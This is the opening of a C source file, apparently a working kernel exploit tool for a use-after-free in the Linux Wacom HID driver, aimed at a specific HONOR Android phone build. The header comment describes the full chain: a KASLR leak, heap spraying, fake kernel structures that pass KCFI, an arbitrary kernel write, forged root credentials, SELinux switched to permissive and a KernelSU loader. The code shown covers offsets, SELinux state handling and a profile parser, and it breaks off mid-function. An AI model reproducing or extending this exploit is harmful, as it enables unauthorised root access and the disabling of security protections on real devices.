/*
 * CVE-2026-99491 - HID wacom: dangling sibling touch_input UAF -> controlled call
 * Target : HONOR YLP-W00, kernel 6.12.58-android16-6-g142ddad31e60 (117)
 * Kernel : drivers/hid/wacom_wac.c as of 6.12.58 (pre-6.12.117 fix
 *          ef32877368a7 / 1178927ffa54)
 * SELinux: Enforcing at entry (uhid write + evdev read allowed for shell)
 * Patches: absent (shared->touch_input never cleared on sibling removal)
 * Mitig. : CFI_CLANG=y (KCFI), KASLR on (slide leaked here), SMEP/SMAP on
 * Status : TOOL - single mode (real_cred); `--help` carries usage
 *
 * Modes
 * -----
 *   real_cred  [verified]     forged cred -> eqreal -> setcon -> permissive,
 *                             inline KSU; default and only mode; verified on
 *                             117 with the uinput-carried chain.
 *
 * All kernel addresses, struct offsets, capability limits, spray geometry
 * and KSU paths come from a flat JSON profile loaded at runtime
 * (--profile PATH, env CVE99491_PROFILE, or the workdir profile.json).
 *
 * Shared chain
 * ------------
 * 1. Anchor device A (uhid): its descriptor carries a forged ToolSerial
 *    usage array (wacom_wac_pen_serial_enforce OOB read, CVE-2026-98499)
 *    so an INPUT2 report reads 32 bits at A + serial_read_base_off +
 *    4*index and delivers them as EV_MSC/MSC_SERIAL on A's evdev node.
 *    The waitq self-pointer indices yield the uhid_device base and the
 *    worker.func indices yield the KASLR slide.  An InRange=0 report
 *    clears wacom_wac->serial[0] (wacom_wac_pen_report), so reads repeat.
 * 2. A's input_buf data area is rewritten verbatim by every UHID_INPUT2
 *    write, so it hosts fake structures at the profile's c_off_* offsets.
 *    The persistent chain (pchain_first/pchain_re/pc_write) and the
 *    uinput chain (uchain_re) turn one pre-filled input_value into an
 *    8-byte kernel write at an arbitrary target.
 * 3. The 99491 UAF frees the sibling touch input_dev (kmalloc-2k); the
 *    survivor's MUTE_DEVICE report calls input_event() on it.  Reclaiming
 *    the slot with an skb payload yields a fake input_dev with
 *    evbit=EV_SW, swbit=SW_MUTE_DEVICE, event_lock=0, max_vals=2 and
 *    grab = fake input_handle.  input_pass_values() then calls the
 *    KCFI-checked handle_events pointer.
 * 4. The fake input_handle points at a fake input_handler whose event is
 *    input_inject_event; that stores one pre-filled input_value through
 *    D->vals (an arbitrary kernel pointer) on a fake input_dev in the
 *    anchor input_buf.  A trailing EV_SYN/SYN_REPORT entry is dropped
 *    unless EV_SYN is set in D->evbit.
 * 5. A pad-triggered retrigger drains the spray sockets first; a missed
 *    respray would feed an unowned object to input_event().  The
 *    bootstrap and every retrigger are therefore oracle-verified: the
 *    close-time kmem:kfree identifies the real touch sibling (the three
 *    same-site wacom allocations are candidates; only the touch is freed
 *    in the armed window), an immediate sniff chunk is checked for an
 *    skb allocation at that pointer, and the run parks instead of
 *    triggering when the oracle cannot confirm the reclaim.
 * 6. Once a uinput input_dev's grab is pointed at the anchor handle, no
 *    pad report is needed: every later chain write rewrites the anchor
 *    and injects one evdev event.  EV_ABS axes rotate and are primed
 *    because uinput drops an event equal to its stored absinfo value; an
 *    EV_SYN write pairs a dropped EV_PWR with SYN_REPORT so the flush
 *    stores the kernel's eight zero bytes at the target.  The
 *    input_dev_list walk finds that device from the static global; slab
 *    reads use n+1-byte guarded copies so the source stays inside the
 *    cache's hardened-usercopy region.
 *
 * Endgame
 * -------
 * real_cred:  The KCFI ids from the profile (0xb87c5ccb for
 *    input_pass_values -> handle_events and 0x76675260 for
 *    input_handle_events_default -> handler->event) must match the chain
 *    functions; a HID callback is not KCFI-compatible with
 *    call_usermodehelper.  Retargeting the anchor's outq[0] turns
 *    uhid_char_read() into an arbitrary 4 KiB read (copy_to_user ends on a
 *    PROT_NONE guard page, so the -EFAULT path skips the kfree).  The read
 *    walks __per_cpu_offset[] -> rq->curr -> task; a comm marker proves
 *    the task pointer, and init_cred is the template for the forged cred.
 *    After the early bootstrap the uinput trigger carries the chain, so
 *    the per-write reclaim races disappear; chain writes install the
 *    forged cred at task->cred, restore real_cred's high half, then
 *    overwrite real_cred so cred == real_cred.  setcon() to the profile's
 *    selinux_shell_domain commits a normal shell-domain cred; the outq is
 *    disarmed, enforcing is restored, and /system/bin/sh runs in place as
 *    uid 0.  --ksu
 *    reopens the permissive window (enforcing byte only) and runs the
 *    inline loader.
 *
 * The uhid/input/cred/task/rq/selinux offsets and the target build's
 * symbols all come from the runtime JSON profile; the source tree ships the
 * verified profile.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <linux/uinput.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/inotify.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/klog.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"
#include "parked.h"
#include "profile.h"

static struct cve99491_profile g_prof;
static struct ksu_features g_ksu_feat = { .su_compat = 1, .shell_adb_only = 0 };

/* Configured CPU count, bounded by the cpu_set_t capacity.  The device
 * may have more than 8 CPUs; all CPU-indexed loops use this value instead
 * of a hard-coded 8. */
static int cpu_count(void) {
    long n = sysconf(_SC_NPROCESSORS_CONF);

    if (n < 1)
        n = 1;
    if (n > CPU_SETSIZE)
        n = CPU_SETSIZE;
    return (int)n;
}

extern int ko_syms_check(const char *path, const char *release, int *count_out,
                         char *err, size_t errlen);

#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD   "wacom-pair-pad"
#define NAME_ANCHOR "wacom-anchor"

/* Profile-derived symbols and layout values. */
#define SYM_UHID_WORKER   (g_prof.sym_uhid_worker)
#define SYM_IHE_DEFAULT   (g_prof.sym_ihe_default)
#define SYM_INJECT_EVENT  (g_prof.sym_inject_event)
#define SYM_SELINUX_STATE (g_prof.sym_selinux_state)
#define UHID_WAITQ_SELF   (g_prof.uhid_waitq_self)
#define INIT_CRED_ADDR    (g_prof.sym_init_cred)
#define SYM_PER_CPU_OFFSET (g_prof.sym_per_cpu_offset)
#define SYM_RUNQUEUES     (g_prof.sym_runqueues)
#define SYM_INPUT_DEV_LIST (g_prof.sym_input_dev_list)
#define RQ_OFF_CURR       (g_prof.rq_off_curr)
#define RQ_OFF_IDLE       (g_prof.rq_off_idle)
#define TS_OFF_CRED       (g_prof.ts_off_cred)
#define TS_OFF_REAL_CRED  (g_prof.ts_off_real_cred)
#define TS_OFF_COMM       (g_prof.ts_off_comm)

#define UHID_DATA_OFF     (g_prof.uhid_input_buf_data_off)
#define UHID_HEAD_OFF     (g_prof.uhid_waitq_head_off)
#define UHID_OUTQ_OFF     (g_prof.uhid_outq_off)
#define IDX_WAITQ_LO \
    ((int)((g_prof.uhid_waitq_self - g_prof.uhid_serial_read_base_off) / 4))
#define IDX_WAITQ_HI      (IDX_WAITQ_LO + 1)
#define IDX_WORKER_LO \
    ((int)((g_prof.uhid_worker_func_off - \
            g_prof.uhid_serial_read_base_off) / 4))
#define IDX_WORKER_HI     (IDX_WORKER_LO + 1)

#define C_OFF_H           (g_prof.c_off_h)
#define C_OFF_P           (g_prof.c_off_p)
#define C_OFF_D           (g_prof.c_off_d)
#define C_OFF_E           (g_prof.c_off_e)
#define C_OFF_SCRATCH     (g_prof.c_off_scratch)
#define C_OFF_FAKE        (g_prof.c_off_fake)

#define IH_DEV_OFF        (g_prof.input_handle_dev_off)
#define IH_HANDLER_OFF    (g_prof.input_handle_handler_off)
#define IH_EVENTS_OFF     (g_prof.input_handle_events_off)
#define IHANDLER_EVENT_OFF (g_prof.input_handler_event_off)

#define IDEV_EVBIT_OFF    (g_prof.input_dev_evbit_off)
#define IDEV_SWBIT_OFF    (g_prof.input_dev_swbit_off)
#define IDEV_GRAB_OFF     (g_prof.input_dev_grab_off)
#define IDEV_EVENT_LOCK_OFF (g_prof.input_dev_event_lock_off)
#define IDEV_NUM_VALS_OFF (g_prof.input_dev_num_vals_off)
#define IDEV_MAX_VALS_OFF (g_prof.input_dev_max_vals_off)
#define IDEV_VALS_OFF     (g_prof.input_dev_vals_off)
#define IDEV_ABSBIT_OFF   (g_prof.input_dev_absbit_off)
#define IDEV_ABSINFO_OFF  (g_prof.input_dev_absinfo_off)
#define IDEV_EVENT_OFF    (g_prof.input_dev_event_off)
#define IDEV_HLIST_OFF    (g_prof.input_dev_hlist_off)
#define IDEV_INHIBITED_OFF (g_prof.input_dev_inhibited_off)
#define IDEV_ID_OFF       (g_prof.input_dev_id_off)
#define IDEV_NODE_OFF     (g_prof.input_dev_node_off)
#define ABSINFO_SIZE      (g_prof.absinfo_size)

#define CRED_SIZE         (g_prof.cred_bytes)
#define CRED_REQ          (g_prof.cred_req)
#define CR_UID            (g_prof.cred_uid_off)
#define CR_EUID           (g_prof.cred_euid_off)
#define CR_SECUREBITS     (g_prof.cred_securebits_off)
#define CR_CAPPRM         (g_prof.cred_cap_permitted_off)
#define CR_CAPBSET        (g_prof.cred_cap_bset_off)
#define CR_CAP_EFF        (g_prof.cred_cap_effective_off)
#define CR_SECURITY       (g_prof.cred_security_off)
#define CR_USER           (g_prof.cred_user_off)
#define CR_USER_NS        (g_prof.cred_user_ns_off)
#define CR_RCU_OFF        (g_prof.cred_rcu_off)
#define CR_RCU_SIZE       (g_prof.cred_rcu_size)

#define SEL_ENF_OFF       (g_prof.selinux_enforcing_off)
#define SEL_RESTORE       (g_prof.selinux_restore_value)

/* The word written at selinux_state+0 to bring the policy "live": initialized=1
 * at *its* byte offset, enforcing byte cleared.  Derived from the profile layout
 * instead of trusting selinux_restore_value, because a stale/imported profile
 * may still carry an old layout value (e.g. 0x100), which lands on the wrong
 * byte and leaves initialized=0 -> the kernel silently downgrades setcon to
 * SECINITSID_KERNEL. */
static unsigned g_sel_orig;          /* selinux_state +0 : enforcing/initialized/policycap[0..1] */
static unsigned g_sel_orig2;         /* selinux_state +4 : policycap[2..5] (EXTSOCKCLASS at +4) */
static unsigned g_sel_orig3;         /* selinux_state +8 : policycap[6..7] + android netlink bits */
/* g_sel_orig_ok means exactly one thing: the three words above were READ BACK
 * from the kernel and every byte was a plausible bool.  It used to be set
 * unconditionally, so "we read the real head" and "we guessed a 6.6-shaped
 * head" shared one flag and both restore paths wrote all 12 bytes.
 *
 * On older layouts the guessed 0x01010101 x3 expands to bytes that are wrong
 * for a clean boot (e.g. checkreqprot=1 and extra policycap bits), and one of
 * them changes how permissive is evaluated.  That is how a "restore" left the
 * policy subtly degraded instead of restored.
 *
 * g_sel_word_mask now bounds what a restore may touch: 0x7 = all three words
 * only when the head was really read; 0x1 = just the first word otherwise. */
static int g_sel_orig_ok;
static unsigned g_sel_word_mask = 1;

static unsigned sel_restore_word(void) {
    int io = (int)g_prof.selinux_initialized_off;
    int eo = (int)g_prof.selinux_enforcing_off;
    unsigned w;

    if (io < 0 || io > 3)
        return (unsigned)SEL_RESTORE;
    /* Read-modify-write of the 4-byte head instead of a bare constant.
     * A constant zeroes the bytes it does not mean to own: on older layouts
     * that includes checkreqprot@+1 and policycap[0]@+3 (the EXTSOCKCLASS
     * class set), which is how a "restore" can still leave the policy subtly
     * degraded.  Take
     * the value read before the permissive store, clear only the enforcing
     * byte and set only the initialized byte. */
    w = g_sel_orig_ok ? g_sel_orig : (unsigned)SEL_RESTORE;
    if (eo >= 0 && eo < 4)
        w &= ~(0xffu << (8 * eo));
    w |= 1u << (8 * io);
    return w;
}
#define CAP_FULL          (g_prof.cap_full_mask)
#define CAP_FULL_HI       ((unsigned)(CAP_FULL >> 32))
#define CAP_LOW_MASK      ((1ULL << g_prof.cap_last_cap) - 1)

#define CRED_SITE_LOW21   (g_prof.cred_site_low21)

/* tracefs kmem oracle constants. */
#define TR_PATH "/sys/kernel/tracing"
#define TR_PAGE 4096UL

/* Capability ABI version (not device-specific). */
#define CAP_VERSION_3 0x20080522U

/* Device-side runtime paths.  Defaults live under the bootstrap workdir;
 * run_paths_init() switches them to the effective profile/CLI workdir so
 * the RUN/PARKED markers and logs move with --workdir. */
/* selinux_state word we intend to keep while permissive (enforcing bit
 * cleared, every other bit -- including "initialized" -- preserved). */
/* --- socket-class probe ------------------------------------------------
 * Creating a PF_QIPCRTR socket makes SELinux log the class it mapped the
 * family to: "qipcrtr_socket" when the extended-socket-class path is live,
 * the generic "socket" class when it is not.  Everything we care about
 * (AGM's QMI control socket, vendor HALs) depends on that mapping, so we
 * sample it before touching anything and again after the restore.
 * Returns 2 = qipcrtr_socket, 1 = generic socket, 0 = inconclusive.
 */
static int qrtr_class_probe(void)
{
    char buf[1 << 16];
    int fd, n;
    const char *hit;

    klogctl(5, NULL, 0);                 /* clear kernel ring */
    fd = socket(42 /* PF_QIPCRTR */, SOCK_DGRAM, 0);
    if (fd >= 0)
        close(fd);
    usleep(250000);
    memset(buf, 0, sizeof(buf));
    n = klogctl(3, buf, (int)sizeof(buf) - 1);   /* read all */
    if (n <= 0)
        return 0;
    if (strstr(buf, "tclass=qipcrtr_socket"))
        return 2;
    hit = strstr(buf, "tclass=socket");
    if (hit)
        return 1;
    return 0;
}

static char g_run_dir[192] = CVE99491_WORKDIR;
static char g_run_log[224] = CVE99491_WORKDIR "/tool.log";
static char g_run_bootid[224] = CVE99491_WORKDIR "/tool.bootid";
static char g_run_out[224] = CVE99491_WORKDIR "/cred.out";

static void run_paths_init(const char *dir) {
    snprintf(g_run_dir, sizeof(g_run_dir), "%s", dir);
    snprintf(g_run_log, sizeof(g_run_log), "%s/tool.log", dir);
    snprintf(g_run_bootid, sizeof(g_run_bootid), "%s/tool.bootid", dir);
    snprintf(g_run_out, sizeof(g_run_out), "%s/cred.out", dir);
}

#define SELINUX_SHELL  (g_prof.selinux_shell_domain)

/* --- flat JSON profile parser (dependency-free) ---------------------- */

struct pj_num {
    const char *key;
    size_t off;
    int width; /* 4 = unsigned int, 8 = unsigned long long */
};

struct pj_str {
    const char *key;
    size_t off;
    size_t cap;
};

#define PJ_NUM(key, field, width) \
    { key, offsetof(struct cve99491_profile, field), width }
#define PJ_STR(key, field) \
    { key, offsetof(struct cve99491_profile, field), \
      sizeof(((struct cve99491_profile *)0)->field) }

static const struct pj_num pj_nums[] = {
    PJ_NUM("format", format, 4),
    PJ_NUM("verified", verified, 4),
    PJ_NUM("page_size", page_size, 4),

    PJ_NUM("sym_uhid_worker", sym_uhid_worker, 8),
    PJ_NUM("sym_ihe_default", sym_ihe_default, 8),
    PJ_NUM("sym_inject_event", sym_inject_event, 8),
    PJ_NUM("sym_selinux_state", sym_selinux_state, 8),
    PJ_NUM("sym_init_cred", sym_init_cred, 8),
    PJ_NUM("sym_per_cpu_offset", sym_per_cpu_offset, 8),
    PJ_NUM("sym_runqueues", sym_runqueues, 8),
    PJ_NUM("sym_input_dev_list", sym_input_dev_list, 8),

    PJ_NUM("cred_site_low21", cred_site_low21, 8),
    PJ_NUM("kcfi_handle_events", kcfi_handle_events, 8),
    PJ_NUM("kcfi_handler_event", kcfi_handler_event, 8),

    PJ_NUM("c_off_h", c_off_h, 4),
    PJ_NUM("c_off_p", c_off_p, 4),
    PJ_NUM("c_off_d", c_off_d, 4),
    PJ_NUM("c_off_e", c_off_e, 4),
    PJ_NUM("c_off_scratch", c_off_scratch, 4),
    PJ_NUM("c_off_fake", c_off_fake, 4),

    PJ_NUM("ts_off_cred", ts_off_cred, 4),
    PJ_NUM("ts_off_real_cred", ts_off_real_cred, 4),
    PJ_NUM("ts_off_comm", ts_off_comm, 4),
    PJ_NUM("rq_off_curr", rq_off_curr, 4),
    PJ_NUM("rq_off_idle", rq_off_idle, 4),

    PJ_NUM("uhid_input_buf_data_off", uhid_input_buf_data_off, 4),
    PJ_NUM("uhid_waitq_head_off", uhid_waitq_head_off, 4),
    PJ_NUM("uhid_outq_off", uhid_outq_off, 4),
    PJ_NUM("uhid_rd_data_off", uhid_rd_data_off, 4),
    PJ_NUM("uhid_worker_off", uhid_worker_off, 4),
    PJ_NUM("uhid_worker_func_off", uhid_worker_func_off, 4),
    PJ_NUM("uhid_serial_read_base_off", uhid_serial_read_base_off, 4),
    PJ_NUM("uhid_waitq_self", uhid_waitq_self, 4),

    PJ_NUM("input_dev_size", input_dev_size, 4),
    PJ_NUM("input_dev_evbit_off", input_dev_evbit_off, 4),
    PJ_NUM("input_dev_swbit_off", input_dev_swbit_off, 4),
    PJ_NUM("input_dev_grab_off", input_dev_grab_off, 4),
    PJ_NUM("input_dev_event_lock_off", input_dev_event_lock_off, 4),
    PJ_NUM("input_dev_num_vals_off", input_dev_num_vals_off, 4),
    PJ_NUM("input_dev_max_vals_off", input_dev_max_vals_off, 4),
    PJ_NUM("input_dev_vals_off", input_dev_vals_off, 4),
    PJ_NUM("input_dev_absbit_off", input_dev_absbit_off, 4),
    PJ_NUM("input_dev_absinfo_off", input_dev_absinfo_off, 4),
    PJ_NUM("input_dev_event_off", input_dev_event_off, 4),
    PJ_NUM("input_dev_hlist_off", input_dev_hlist_off, 4),
    PJ_NUM("input_dev_inhibited_off", input_dev_inhibited_off, 4),
    PJ_NUM("input_dev_id_off", input_dev_id_off, 4),
    PJ_NUM("input_dev_node_off", input_dev_node_off, 4),
    PJ_NUM("absinfo_size", absinfo_size, 4),
    PJ_NUM("input_handle_size", input_handle_size, 4),
    PJ_NUM("input_handle_dev_off", input_handle_dev_off, 4),
    PJ_NUM("input_handle_handler_off", input_handle_handler_off, 4),
    PJ_NUM("input_handle_events_off", input_handle_events_off, 4),
    PJ_NUM("input_handler_event_off", input_handler_event_off, 4),

    PJ_NUM("cred_req", cred_req, 4),
    PJ_NUM("cred_bytes", cred_bytes, 4),
    PJ_NUM("cred_uid_off", cred_uid_off, 4),
    PJ_NUM("cred_euid_off", cred_euid_off, 4),
    PJ_NUM("cred_securebits_off", cred_securebits_off, 4),
    PJ_NUM("cred_cap_permitted_off", cred_cap_permitted_off, 4),
    PJ_NUM("cred_cap_effective_off", cred_cap_effective_off, 4),
    PJ_NUM("cred_cap_bset_off", cred_cap_bset_off, 4),
    PJ_NUM("cred_security_off", cred_security_off, 4),
    PJ_NUM("cred_user_off", cred_user_off, 4),
    PJ_NUM("cred_user_ns_off", cred_user_ns_off, 4),
    PJ_NUM("cred_rcu_off", cred_rcu_off, 4),
    PJ_NUM("cred_rcu_size", cred_rcu_size, 4),

    PJ_NUM("selinux_enforcing_off", selinux_enforcing_off, 4),
    PJ_NUM("selinux_initialized_off", selinux_initialized_off, 4),
    PJ_NUM("selinux_restore_value", selinux_restore_value, 4),

    PJ_NUM("cap_last_cap", cap_last_cap, 4),
    PJ_NUM("cap_full_mask", cap_full_mask, 8),

    PJ_NUM("spray_pairs", spray_pairs, 4),
    PJ_NUM("spray_len", spray_len, 4),
    PJ_NUM("spray_count", spray_count, 4),
    PJ_NUM("spray_spread_ms", spray_spread_ms, 4),
    PJ_NUM("spray_burst_min", spray_burst_min, 4),
    PJ_NUM("spray_burst_step", spray_burst_step, 4),
    PJ_NUM("spray_wait_ms", spray_wait_ms, 4),
    PJ_NUM("spray_hold_wait_ms", spray_hold_wait_ms, 4),
    PJ_NUM("spray_fill", spray_fill, 4),
    PJ_NUM("spray_trigger_rounds", spray_trigger_rounds, 4),
    PJ_NUM("spray_respray_rounds", spray_respray_rounds, 4),
    PJ_NUM("spray_cpu", spray_cpu, 4),
    PJ_NUM("spray_skb_req", spray_skb_req, 4),

    PJ_NUM("pm_txn_get_application_info", pm_txn_get_application_info, 4),
    PJ_NUM("pm_txn_get_package_info", pm_txn_get_package_info, 4),
    PJ_NUM("pm_user_id", pm_user_id, 4),
};

static const struct pj_str pj_strs[] = {
    PJ_STR("cve", cve),
    PJ_STR("release", release),
    PJ_STR("arch", arch),
    PJ_STR("label", label),
    PJ_STR("pm_binder_lib", pm_binder_lib),
    PJ_STR("pm_service", pm_service),
    PJ_STR("pm_interface", pm_interface),
    PJ_STR("selinux_shell_domain", selinux_shell_domain),
    PJ_STR("ksu_manager", ksu_manager),
    PJ_STR("ksu_manager_apk_root", ksu_manager_apk_root),
    PJ_STR("ksu_workdir", ksu_workdir),
    PJ_STR("ksu_module_name", ksu_module_name),
    PJ_STR("ksu_ksud_name", ksu_ksud_name),
    PJ_STR("ksu_ksud_path", ksu_ksud_path),
    PJ_STR("ksu_ksu_bin_dir", ksu_ksu_bin_dir),
    PJ_STR("ksu_modules_dir", ksu_modules_dir),
    PJ_STR("ksu_lib_subpath", ksu_lib_subpath),
    PJ_STR("ksu_lib_subpath_v8a", ksu_lib_subpath_v8a),
};

static void pj_err(char *err, size_t cap, const char *fmt, ...) {
    va_list ap;

    if (!err || !cap)
        return;
    va_start(ap, fmt);
    vsnprintf(err, cap, fmt, ap);
    va_end(ap);
}

static const char *pj_skip_ws(const char *s, const char *end) {
    while (s < end && (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n'))
        s++;
    return s;
}

static int pj_hex4(const char *s, const char *end, unsigned *out) {
    unsigned v = 0;
    if (end - s < 4)
        return -1;
    for (int i = 0; i < 4; i++) {
        char c = s[i];
        v <<= 4;
        if (c >= '0' && c <= '9')
            v |= (unsigned)(c - '0');
        else if (c >= 'a' && c <= 'f')
            v |= (unsigned)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F')
            v |= (unsigned)(c - 'A' + 10);
        else
            return -1;
    }
    *out = v;
    return 0;
}

static int pj_string(const char **pp, const char *end, char *out, size_t cap) {
    const char *s = *pp;
    size_t used = 0;

    if (s >= end || *s != '"')
        return -1;
    s++;
    while (s < end && *s != '"') {
        unsigned char c = (unsigned char)*s++;
        unsigned v;
        if (c == '\\') {
            if (s >= end)
                return -1;
            c = (unsigned char)*s++;
            if (c == 'u') {
                if (pj_hex4(s, end, &v) != 0)
                    return -1;
                s += 4;
                c = v < 0x80 ? (unsigned char)v : (unsigned char)'?';
            } else if (c == 'n') {
                c = '\n';
            } else if (c == 't') {
                c = '\t';
            } else if (c == 'r') {
                c = '\r';
            } else if (c != '"' && c != '\\' && c != '/') {
                return -1;
            }
        }
        if (used + 1 >= cap)
            return -1;
        out[used++] = (char)c;
    }
    if (s >= end || *s != '"')
        return -1;
    s++;
    out[used] = 0;
    *pp = s;
    return 0;
}

static int pj_token(const char **pp, const char *end, char *out, size_t cap) {
    const char *s = *pp;
    size_t used = 0;

    while (s < end && *s != ',' && *s != '}' && *s != ']' &&
           *s != ' ' && *s != '\t' && *s != '\r' && *s != '\n') {
        if (used + 1 >= cap)
            return -1;
        out[used++] = *s++;
    }
    out[used] = 0;
    if (!used)
        return -1;
    *pp = s;
    return 0;
}

static int pj_apply_num(struct cve99491_profile *p, const char *key,
                        const char *val, char *err, size_t errlen) {
    for (size_t i = 0; i < sizeof(pj_nums) / sizeof(pj_nums[0]); i++) {
        char *endp = NULL;
        unsigned long long v;

        if (strcmp(key, pj_nums[i].key))
            continue;
        if (!val[0] || val[0] == '-') {
            pj_err(err, errlen, "bad number for %s", key);
            return -1;
        }
        errno = 0;
        v = strtoull(val, &endp, 0);
        if (errno != 0 || !endp || *endp != 0) {
            pj_err(err, errlen, "bad number for %s", key);
            return -1;
        }
        if (pj_nums[i].width == 4) {
            unsigned int u = (unsigned int)v;
            if (v > 0xffffffffULL || u != v) {
                pj_err(err, errlen, "number out of range for %s", key);
                return -1;
            }
            memcpy((char *)p + pj_nums[i].off, &u, sizeof(u));
        } else {
            memcpy((char *)p + pj_nums[i].off, &v, sizeof(v));
        }
        return 0;
    }
    return 1; /* unknown key */
}

static int pj_apply_str(struct cve99491_profile *p, const char *key,
                        const char *val, char *err, size_t errlen) {
    for (size_t i = 0; i < sizeof(pj_strs) / sizeof(pj_strs[0]); i++) {
        if (strcmp(key, pj_strs[i].key))
            continue;
        if (strlen(val) + 1 > pj_strs[i].cap) {
            pj_err(err, errlen, "value too long for %s", key);
            return -1;
        }
        snprintf((char *)p + pj_strs[i].off, pj_strs[i].cap, "%s", val);
        return 0;
    }
    /* Addresses may be emitted as hex strings for other JSON tools. */
    return pj_apply_num(p, key, val, err, errlen);
}

static int profile_parse(const char *buf, size_t len,
                         struct cve99491_profile *p, char *err,
                         size_t errlen) {
    const char *s = buf, *end = buf + len;
    char (*seen)[96] = calloc(256, sizeof(*seen));
    int nseen = 0, rc = -1;

    if (!seen) {
        pj_err(err, errlen, "out of memory parsing profile");
        return -1;
    }
    memset(p, 0xff, sizeof(*p));
    memset(p->cve, 0, sizeof(p->cve));
    memset(p->release, 0, sizeof(p->release));
    memset(p->arch, 0, sizeof(p->arch));
    memset(p->label, 0, sizeof(p->label));
    /* OS/app-specific values come from the profile: the PackageManager
     * binder ABI, the manager package/APK root and the target shell
     * domain.  CLI/env overrides are applied after parsing, and missing
     * mandatory keys fail validation.  KernelSU's own paths keep their
     * conventional defaults so a profile may omit them. */
    memset(p->pm_binder_lib, 0, sizeof(p->pm_binder_lib));
    memset(p->pm_service, 0, sizeof(p->pm_service));
    memset(p->pm_interface, 0, sizeof(p->pm_interface));
    p->pm_txn_get_application_info = 0;
    p->pm_txn_get_package_info = 0;
    p->pm_user_id = 0;
    memset(p->ksu_manager, 0, sizeof(p->ksu_manager));
    memset(p->ksu_manager_apk_root, 0, sizeof(p->ksu_manager_apk_root));
    memset(p->selinux_shell_domain, 0, sizeof(p->selinux_shell_domain));
    snprintf(p->ksu_workdir, sizeof(p->ksu_workdir), "%s",
             CVE99491_WORKDIR);
    snprintf(p->ksu_module_name, sizeof(p->ksu_module_name), "kernelsu");
    snprintf(p->ksu_ksud_name, sizeof(p->ksu_ksud_name), "ksud");
    snprintf(p->ksu_ksud_path, sizeof(p->ksu_ksud_path), "/data/adb/ksud");
    snprintf(p->ksu_ksu_bin_dir, sizeof(p->ksu_ksu_bin_dir),
             "/data/adb/ksu/bin");
    snprintf(p->ksu_modules_dir, sizeof(p->ksu_modules_dir),
             "/data/adb/modules");
    snprintf(p->ksu_lib_subpath, sizeof(p->ksu_lib_subpath),
             "lib/arm64/libksud.so");
    snprintf(p->ksu_lib_subpath_v8a, sizeof(p->ksu_lib_subpath_v8a),
             "lib/arm64-v8a/libksud.so");

    s = pj_skip_ws(s, end);
    if (s >= end || *s != '{') {
        pj_err(err, errlen, "profile is not a JSON object");
        goto out;
    }
    s++;
    for (;;) {
        char key[96], val[512];
        int jrc;
        int is_str;

        s = pj_skip_ws(s, end);
        if (s >= end) {
            pj_err(err, errlen, "unterminated profile object");
            goto out;
        }
        if (*s == '}') {
            s++;
            break;
        }
        if (pj_string(&s, end, key, sizeof(key)) != 0) {
            pj_err(err, errlen, "bad profile key");
            goto out;
        }
        for (int k = 0; k < nseen; k++) {
            if (strcmp(seen[k], key) == 0) {
                pj_err(err, errlen, "duplicate profile key: %s", key);
                goto out;
            }
        }
        if (nseen >= 256) {
            pj_err(err, errlen, "too many profile keys");
            goto out;
        }
        snprintf(seen[nseen], sizeof(seen[nseen]), "%s", key);
        nseen++;
        s = pj_skip_ws(s, end);
        if (s >= end || *s != ':') {
            pj_err(err, errlen, "missing ':' after %s", key);
            goto out;
        }
        s = pj_skip_ws(s + 1, end);
        is_str = s < end && *s == '"';
        if (is_str) {
            if (pj_string(&s, end, val, sizeof(val)) != 0) {
                pj_err(err, errlen, "bad string value for %s", key);
                goto out;
            }
            jrc = pj_apply_str(p, key, val, err, errlen);
        } else {
            if (pj_token(&s, end, val, sizeof(val)) != 0) {
                pj_err(err, errlen, "bad value for %s", key);
                goto out;
            }
            jrc = pj_apply_num(p, key, val, err, errlen);
            if (jrc == 1)
                jrc = pj_apply_str(p, key, val, err, errlen);
            if (jrc == 1)
                jrc = 0; /* unknown key (metadata): ignore */
        }
        if (jrc < 0)
            goto out;
        s = pj_skip_ws(s, end);
        if (s < end && *s == ',') {
            s++;
            continue;
        }
        if (s < end && *s == '}') {
            s++;
            break;
        }
        pj_err(err, errlen, "expected ',' or '}' after %s", key);
        goto out;
    }
    s = pj_skip_ws(s, end);
    if (s != end) {
        pj_err(err, errlen, "trailing data after profile object");
        goto out;
    }
    rc = 0;
out:
    free(seen);
    return rc;
}
static int profile_field_isset(const char *base, const struct pj_num *f) {
    if (f->width == 4) {
        unsigned int v;
        memcpy(&v, base + f->off, sizeof(v));
        return v != 0xffffffffu;
    } else {
        unsigned long long v;
        memcpy(&v, base + f->off, sizeof(v));
        return v != ~0ULL;
    }
}

static int pj_fits(unsigned long long off, unsigned long long width,
                    unsigned long long limit) {
    return off <= limit && width <= limit - off;
}

static int pj_overlap(unsigned long long a0, unsigned long long a1,
                      unsigned long long b0, unsigned long long b1) {
    return a0 < b1 && b0 < a1;
}

static int profile_validate(struct cve99491_profile *p, char *err,
                            size_t errlen) {
    unsigned int dev_offs[][2] = {
        { p->input_dev_evbit_off, 8 },
        { p->input_dev_swbit_off, 8 },
        { p->input_dev_grab_off, 8 },
        { p->input_dev_event_lock_off, 4 },
        { p->input_dev_num_vals_off, 4 },
        { p->input_dev_max_vals_off, 4 },
        { p->input_dev_vals_off, 8 },
        { p->input_dev_absbit_off, 8 },
        { p->input_dev_absinfo_off, 8 },
        { p->input_dev_event_off, 8 },
        { p->input_dev_hlist_off, 16 },
        { p->input_dev_inhibited_off, 1 },
        { p->input_dev_id_off, 8 },
        { p->input_dev_node_off, 16 },
    };
    unsigned int regions[6][2];
    int maj = 0, min = 0;
    int udp = getenv("CVE99491_SPRAY_UDP") != NULL;

    for (size_t i = 0; i < sizeof(pj_nums) / sizeof(pj_nums[0]); i++) {
        if (!profile_field_isset((const char *)p, &pj_nums[i])) {
